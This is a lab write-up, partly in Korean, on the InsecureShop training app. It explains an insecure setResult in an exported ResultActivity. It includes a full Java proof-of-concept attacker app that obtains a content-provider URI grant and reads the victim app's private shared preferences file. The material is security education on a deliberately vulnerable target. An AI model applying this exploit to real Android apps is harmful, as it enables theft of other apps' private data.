# [InsecureShop] 14. Insecure Implementation of SetResult in Exported Activity (내보낸 액티비티의 안전하지 않은 SetResult 구현)

- **취약점 유형:** Insecure SetResult in Exported Activity
- **사용 도구:** JADX / ADB / Android Studio
- **CWE:** CWE-940 (Improper Verification of Source of a Communication Channel)

---

## 1. Description (문제 개요)

The insecure implementation used in ResultActivity can be used to access arbitrary content providers.

> ResultActivity의 안전하지 않은 구현을 이용하면 임의의 Content Provider에 접근할 수 있습니다.
>

## 2. 분석 및 풀이 과정

11번 취약점과 매우 유사합니다.

![image.png](images/image.png)

`exported="true"`가 설정되어 있습니다.

ResultActivity에 `setResult(-1, getIntent());` 부분이 있는데, 여기에 제3자 앱이 `grantUriPermission`을 부여받을 수 있도록 인텐트를 전달하면 안드로이드가 이를 처리하게 됩니다.

![image.png](images/image_1.png)

직접 앱을 제작하여 재현했습니다.

- MainActivity.java
    
    ```java
    package com.example.insecureshop11;
    
    import android.app.Activity;
    import android.content.Intent;
    import android.net.Uri;
    import android.os.Bundle;
    import android.view.ViewGroup;
    import android.widget.Button;
    import android.widget.EditText;
    import android.widget.LinearLayout;
    import android.widget.ScrollView;
    import android.widget.TextView;
    
    import java.io.ByteArrayOutputStream;
    import java.io.InputStream;
    import java.nio.charset.StandardCharsets;
    
    public class MainActivity extends Activity {
    
        private static final int REQUEST_READ = 11;
    
        private static final String DEFAULT_URI =
                "content://com.insecureshop.file_provider/root/"
                + "data/data/com.insecureshop/shared_prefs/Prefs.xml";
    
        private EditText uriField;
        private TextView output;
    
        @Override
        protected void onCreate(Bundle savedInstanceState) {
            super.onCreate(savedInstanceState);
    
            LinearLayout layout = new LinearLayout(this);
            layout.setOrientation(LinearLayout.VERTICAL);
            layout.setPadding(28, 28, 28, 28);
    
            TextView hint = new TextView(this);
            hint.setText(
                "Attacker-controlled URI (edit the path after /root/)"
            );
            layout.addView(hint);
    
            uriField = new EditText(this);
            uriField.setSingleLine(false);
            uriField.setMinLines(3);
    
            uriField.setText(
                getIntent().getStringExtra("uri") != null
                    ? getIntent().getStringExtra("uri")
                    : DEFAULT_URI
            );
    
            layout.addView(uriField, new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
            ));
    
            Button button = new Button(this);
            button.setText("Request URI grant and read");
            button.setOnClickListener(v -> requestRead());
            layout.addView(button);
    
            output = new TextView(this);
            output.setTextIsSelectable(true);
            output.setText(
                "Press the button to trigger ResultActivity."
            );
            layout.addView(output);
    
            ScrollView scroll = new ScrollView(this);
            scroll.addView(layout);
            setContentView(scroll);
    
            if (getIntent().getBooleanExtra("auto", false)) {
                requestRead();
            }
        }
    
        private void requestRead() {
    
            Uri requested = Uri.parse(
                uriField.getText().toString().trim()
            );
    
            Intent payload = new Intent();
    
            payload.setClassName(
                "com.insecureshop",
                "com.insecureshop.ResultActivity"
            );
    
            payload.setData(requested);
    
            payload.addFlags(
                Intent.FLAG_GRANT_READ_URI_PERMISSION
            );
    
            output.setText(
                "Requesting permission for: " + requested
            );
    
            try {
                startActivityForResult(payload, REQUEST_READ);
            } catch (Exception e) {
                output.setText(
                    "Could not start ResultActivity: " + e
                );
            }
        }
    
        @Override
        protected void onActivityResult(
            int requestCode,
            int resultCode,
            Intent data
        ) {
            super.onActivityResult(requestCode, resultCode, data);
    
            if (requestCode != REQUEST_READ) return;
    
            if (resultCode != RESULT_OK
                    || data == null
                    || data.getData() == null) {
                output.setText(
                    "No content URI returned (resultCode="
                    + resultCode + ")"
                );
                return;
            }
    
            Uri returned = data.getData();
    
            try (InputStream stream =
                     getContentResolver().openInputStream(returned)) {
    
                if (stream == null) {
                    throw new IllegalStateException("null InputStream");
                }
    
                ByteArrayOutputStream bytes = new ByteArrayOutputStream();
                byte[] buffer = new byte[1024];
                int count;
    
                while ((count = stream.read(buffer)) != -1
                        && bytes.size() < 8192) {
                    bytes.write(
                        buffer, 0,
                        Math.min(count, 8192 - bytes.size())
                    );
                }
    
                output.setText(
                    "READ SUCCESS\n" + returned + "\n\n"
                    + new String(
                        bytes.toByteArray(),
                        StandardCharsets.UTF_8
                    )
                );
    
            } catch (Exception e) {
                output.setText(
                    "READ FAILED\n" + returned + "\n" + e
                );
            }
        }
    }
    
    ```
    

![11_result_read_success.png](images/11_result_read_success.png)

## 3. Impact (파급효과)

**실제로 가능한 것**

- ResultActivity가 인텐트를 처리하지만 검증이 없어 내부 요청이 가능합니다.

**추가로 가능할 수 있는 것**

내부에서 인텐트로 위험한 처리를 수행하는 기능이 있다면 명령 수행이 가능합니다.

## 4. 회고

**OWASP Mobile Top 10 (2024):** M8 – Security Misconfiguration (보안 구성 오류)

**참고 자료** (필요시 추가)

- 참고한 문서 및 Write-up 링크
